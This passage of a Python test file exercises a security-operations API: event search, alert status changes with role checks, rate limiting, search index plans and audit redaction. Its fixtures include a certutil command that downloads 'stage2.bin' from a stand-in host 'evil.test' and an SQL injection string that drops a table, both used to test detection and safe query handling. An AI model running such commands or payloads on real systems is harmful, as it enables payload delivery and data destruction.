        assert r_unauth.status_code == 401
    r_patch_unauth = unauth_client.patch(
        f"/api/v1/alerts/{a1_id}/status",
        json={"status": "acknowledged"},
        headers={"X-Role": "admin"},
    )
    assert r_patch_unauth.status_code == 401

    app_auth = create_app()
    app_auth.dependency_overrides[get_db] = _override_get_db
    app_auth.dependency_overrides[get_token_verifier] = lambda: TestTokenVerifier()
    fake_rl = FakeRateLimitRedis(allow=True)
    app_auth.dependency_overrides[get_rate_limit_redis_service] = lambda: fake_rl
    client = TestClient(app_auth)

    ro_headers = {"Authorization": "Bearer tok-readonly"}
    an_headers = {"Authorization": "Bearer tok-analyst"}

    try:
        # 2. Week 7 Events routes + FTS parameter tests
        r_ev_fts = client.get(
            "/api/v1/events",
            params={"source": "sysmon", "command_line": "certutil.exe urlcache", "domain": "beacon.day45-fts.test", "limit": 100},
            headers=ro_headers,
        )
        assert r_ev_fts.status_code == 200
        assert any(item["event_id"] == ev_id for item in r_ev_fts.json()["items"])

        r_ev = client.get(
            "/api/v1/events",
            params={"source": "sysmon", "command_line": "certutil urlcache", "domain": "beacon.day45-fts.test", "limit": 100},
            headers=ro_headers,
        )
        assert r_ev.status_code == 200
        assert any(item["event_id"] == ev_id for item in r_ev.json()["items"])

        r_ev_search = client.get(
            "/api/v1/events",
            params={"search": "day45-fts", "limit": 100},
            headers=ro_headers,
        )
        assert r_ev_search.status_code == 200
        assert any(item["event_id"] == ev_id for item in r_ev_search.json()["items"])

        r_ev_exact_dom = client.get(
            "/api/v1/events",
            params={"domain": "day45-fts.test", "limit": 100},
            headers=ro_headers,
        )
        assert r_ev_exact_dom.status_code == 200
        assert not any(item["event_id"] == ev_id for item in r_ev_exact_dom.json()["items"])

        # Parameterized SQLi payload rejected or returns safely without error
        r_sqli = client.get(
            "/api/v1/events",
            params={"command_line": "'; DROP TABLE normalized_events; --"},
            headers=ro_headers,
        )
        assert r_sqli.status_code == 200
        assert r_sqli.json()["count"] == 0

        r_ev_one = client.get(f"/api/v1/events/{ev_id}", headers=ro_headers)
        assert r_ev_one.status_code == 200
        assert r_ev_one.json()["event_id"] == ev_id
        assert client.get(f"/api/v1/events/{uuid4()}", headers=ro_headers).status_code == 404
        assert client.get("/api/v1/events?bad_param=1", headers=ro_headers).status_code == 422

        # 3. Alerts GET + `?since=` cursor + detail
        assert client.get("/api/v1/alerts", headers={"Authorization": "Bearer bad-tok"}).status_code == 401
        r_alerts = client.get("/api/v1/alerts", params={"host": "api-host-01"}, headers=ro_headers)
        assert r_alerts.status_code == 200
        assert r_alerts.json()["total"] == 1
        assert r_alerts.json()["items"][0]["alert_id"] == a1_id

        r_alert_det = client.get(f"/api/v1/alerts/{a1_id}", headers=ro_headers)
        assert r_alert_det.status_code == 200
        assert len(r_alert_det.json()["linked_events"]) == 1
        assert client.get("/api/v1/alerts/not-a-uuid", headers=ro_headers).status_code == 422
        assert client.get(f"/api/v1/alerts/{uuid4()}", headers=ro_headers).status_code == 404
        assert client.get("/api/v1/alerts?limit=0", headers=ro_headers).status_code == 422
        assert client.get("/api/v1/alerts?since=2026-12-05T10:00:00", headers=ro_headers).status_code == 422

        # Capture cursor right before updating alert 1, then verify `?since=` catches updated alert
        cursor_before_update = r_alert_det.json()["updated_at"]

        # 4. RBAC: read_only denied 403 on alert mutation; analyst succeeds 200
        r_ro_patch = client.patch(
            f"/api/v1/alerts/{a1_id}/status",
            json={"status": "acknowledged"},
            headers=ro_headers,
        )
        assert r_ro_patch.status_code == 403

        r_bad_status = client.patch(
            f"/api/v1/alerts/{a1_id}/status",
            json={"status": "OPEN"},
            headers=an_headers,
        )
        assert r_bad_status.status_code == 422

        r_an_patch = client.patch(
            f"/api/v1/alerts/{a1_id}/status",
            json={"status": "acknowledged", "reason": "Confirmed certutil C2 fetch"},
            headers=an_headers,
        )
        assert r_an_patch.status_code == 200
        assert r_an_patch.json()["current_status"] == "acknowledged"
        assert r_an_patch.json()["alert"]["status_updated_by"] == "soc_analyst"

        # Invalid backward transition returns 409 Conflict
        r_409 = client.patch(
            f"/api/v1/alerts/{a1_id}/status",
            json={"status": "open"},
            headers=an_headers,
        )
        assert r_409.status_code == 409

        # Polling `?since=` captures the updated alert cleanly in ascending cursor order
        r_poll = client.get(
            "/api/v1/alerts",
            params={"since": cursor_before_update, "limit": 50},
            headers=ro_headers,
        )
        assert r_poll.status_code == 200
        polled_ids = [item["alert_id"] for item in r_poll.json()["items"]]
        assert a1_id in polled_ids
        assert a2_id in polled_ids

        # 5. Incidents GET + detail
        r_inc = client.get("/api/v1/incidents", params={"host": "api-host-01"}, headers=ro_headers)
        assert r_inc.status_code == 200
        assert r_inc.json()["total"] == 1
        r_inc_det = client.get(f"/api/v1/incidents/{inc_id}", headers=ro_headers)
        assert r_inc_det.status_code == 200
        assert r_inc_det.json()["incident_id"] == inc_id
        assert r_inc_det.json()["llm_triage_summary"] is None
        assert r_inc_det.json()["llm_recommended_actions"] == []
        assert len(r_inc_det.json()["alerts"]) == 1
        assert client.get(f"/api/v1/incidents/{uuid4()}", headers=ro_headers).status_code == 404

        # 6. Pipeline Stats
        r_stats = client.get("/api/v1/stats/pipeline", headers=ro_headers)
        assert r_stats.status_code == 200
        st_body = r_stats.json()
        assert st_body["alerts_total"] >= 2
        assert st_body["incidents_total"] >= 1
        assert st_body["sigma_enabled"] is False

        # 7. Rate-limit HTTP 429 + Retry-After header enforcement
        fake_rl.allow = False
        fake_rl.retry_after = 42
        r_429 = client.get("/api/v1/alerts", headers=ro_headers)
        assert r_429.status_code == 429
        assert r_429.headers.get("Retry-After") == "42"
    finally:
        asyncio.run(_cleanup_day44_45_pg(fac))
        asyncio.run(eng.dispose())


def test_day45_postgres_failure_rollback_and_sanitized_500() -> None:
    """Verify PostgreSQL outage rolls back cleanly and emits sanitized HTTP 500."""
    class ExplodingDb:
        def __init__(self) -> None:
            self.rolled_back = False

        async def scalar(self, *args: Any, **kwargs: Any) -> Any:
            raise SQLAlchemyError("postgresql://autosoc:TopSecretPg99@localhost:5432/db down")

        async def rollback(self) -> None:
            self.rolled_back = True

    exploding_db = ExplodingDb()
    principal = AuthenticatedPrincipal(
        user_id="u-an",
        username="soc_analyst",
        role=AuthRoleEnum.ANALYST,
        tenant_id="default",
    )

    class AllowVerifier:
        async def verify_access_token(self, token: str) -> AuthenticatedPrincipal:
            return principal

    app_fail = create_app()
    app_fail.dependency_overrides[get_token_verifier] = lambda: AllowVerifier()

    async def _yield_bad_db():
        yield exploding_db

    app_fail.dependency_overrides[get_db] = _yield_bad_db
    client = TestClient(app_fail, raise_server_exceptions=False)
    resp = client.get("/api/v1/alerts", headers={"Authorization": "Bearer tok"})
    assert resp.status_code == 500
    assert resp.json() == {"message": "Internal Server Error"}
    assert "TopSecretPg99" not in resp.text
    assert exploding_db.rolled_back is True


def test_day45_fts_plan_polling_tiebreak_audit_and_corrupt_redis_live_pg() -> None:
    """Verify `?since=` tie-breaking, GIN FTS EXPLAIN plans, audit redaction, & corrupt Redis cache resilience."""
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())
    assert Settings().SIGMA_DETECTION_ENABLED is False

    from app.alerts.schemas import AlertQueryParams
    from app.audit.logger import build_audit_event_record
    from app.incidents.schemas import IncidentQueryParams

    class CorruptRedis:
        async def get_alert_dedup_mapping(self, dedup_hash: str) -> Any:
            return "not-a-valid-uuid-junk"

        async def set_alert_dedup_mapping(self, *args: Any, **kwargs: Any) -> bool:
            return False

    async def _run() -> None:
        await _init_schema_clean(pg_uri)
        eng = create_async_engine(pg_uri, poolclass=NullPool)
        fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False)
        await _cleanup_day44_45_pg(fac)

        try:
            alert_svc = AlertService(min_severity_to_alert=2)
            inc_svc = IncidentService()

            async with fac() as s:
                # 1. Corrupt Redis value still persists & creates valid Alert in PostgreSQL
                n1, d1 = await _seed_event_and_detection(
                    s,
                    host="tiebreak-host-01",
                    command_line="certutil.exe -urlcache -f https://evil.test/stage2.bin",
                    domain="c2.tiebreak-fts.test",
                    event_timestamp="2026-12-05T11:00:00Z",
                )
                n2, d2 = await _seed_event_and_detection(
                    s,
                    host="tiebreak-host-02",
                    event_timestamp="2026-12-05T11:01:00Z",
                )
                out1 = await alert_svc.process_detection_result(
                    s, d1, n1, redis_cache=CorruptRedis()
                )
                out2 = await alert_svc.process_detection_result(
                    s, d2, n2, redis_cache=CorruptRedis()
                )
                assert out1.disposition == "created" and out1.record is not None
                assert out2.disposition == "created" and out2.record is not None
                await inc_svc.group_alert(s, out1.record)

                # 2. Force identical updated_at on two alerts and verify `(updated_at ASC, alert_id ASC)` tie-break
                shared_ts = datetime(2026, 12, 5, 11, 5, 0, tzinfo=timezone.utc)
                await s.execute(
                    text("UPDATE alerts SET updated_at = :ts WHERE alert_id IN (:a1, :a2)"),
                    {
                        "ts": shared_ts,
                        "a1": out1.record.alert_id,
                        "a2": out2.record.alert_id,
                    },
                )
                await s.commit()

                listed = await alert_svc.list_alerts(
                    s,
                    AlertQueryParams(
                        since="2026-12-05T11:05:00Z",
                        search="Encoded PowerShell",
                        limit=50,
                    ),
                )
                returned_ids = [
                    item.alert_id
                    for item in listed.items
                    if item.alert_id in {out1.record.alert_id, out2.record.alert_id}
                ]
                expected_tie_order = sorted([out1.record.alert_id, out2.record.alert_id])
                assert returned_ids == expected_tie_order

                inc_list = await inc_svc.list_incidents(
                    s,
                    IncidentQueryParams(search="tiebreak-host-01", limit=20),
                )
                assert inc_list.total == 1

                # 3. Verify PostgreSQL GIN FTS expressions bind to our 4 Day 44 GIN indexes
                await s.execute(text("SET LOCAL enable_seqscan = off"))
                plan_queries = {
                    "idx_normalized_events_command_line_fts": (
                        "EXPLAIN SELECT id FROM normalized_events "
                        "WHERE to_tsvector('simple', coalesce(command_line, '')) @@ plainto_tsquery('simple', :q)"
                    ),
                    "idx_normalized_events_domain_fts": (
                        "EXPLAIN SELECT id FROM normalized_events "
                        "WHERE to_tsvector('simple', coalesce(domain, '')) @@ plainto_tsquery('simple', :q)"
                    ),
                    "idx_alerts_search_fts": (
                        "EXPLAIN SELECT id FROM alerts "
                        "WHERE to_tsvector('simple', coalesce(rule_name, '') || ' ' || coalesce(title, '') || ' ' || coalesce(description, '') || ' ' || coalesce(notes, '')) @@ plainto_tsquery('simple', :q)"
                    ),
                    "idx_incidents_search_fts": (
                        "EXPLAIN SELECT id FROM incidents "
                        "WHERE to_tsvector('simple', coalesce(title, '') || ' ' || coalesce(description, '') || ' ' || coalesce(summary, '') || ' ' || coalesce(notes, '')) @@ plainto_tsquery('simple', :q)"
                    ),
                }
                for expected_idx, sql_text in plan_queries.items():
                    plan_lines = "\n".join(
                        (
                            await s.scalars(
                                text(sql_text),
                                {"q": "certutil.exe" if "command_line" in expected_idx else "Encoded"},
                            )
                        ).all()
                    )
                    assert expected_idx in plan_lines, f"Expected {expected_idx} in plan:\n{plan_lines}"
                await s.rollback()

            # 4. Audit helper secret redaction check
            assert out1.alert is not None
            audit_rec = build_audit_event_record(
                event_type="alert.lifecycle.transition",
                actor="analyst_one",
                actor_role="analyst",
                resource_type="alert",
                resource_id=out1.alert.alert_id,
                action="update_status",
                outcome="success",
                correlation_id="req-audit-1",
                details={"reason": "Closed after token Bearer SecretAuditToken999 check"},
            )
            assert audit_rec["event_type"] == "alert.lifecycle.transition"
            assert audit_rec["action"] == "update_status"
            assert "SecretAuditToken999" not in str(audit_rec)
        finally:
            await _cleanup_day44_45_pg(fac)
            await eng.dispose()

    asyncio.run(_run())

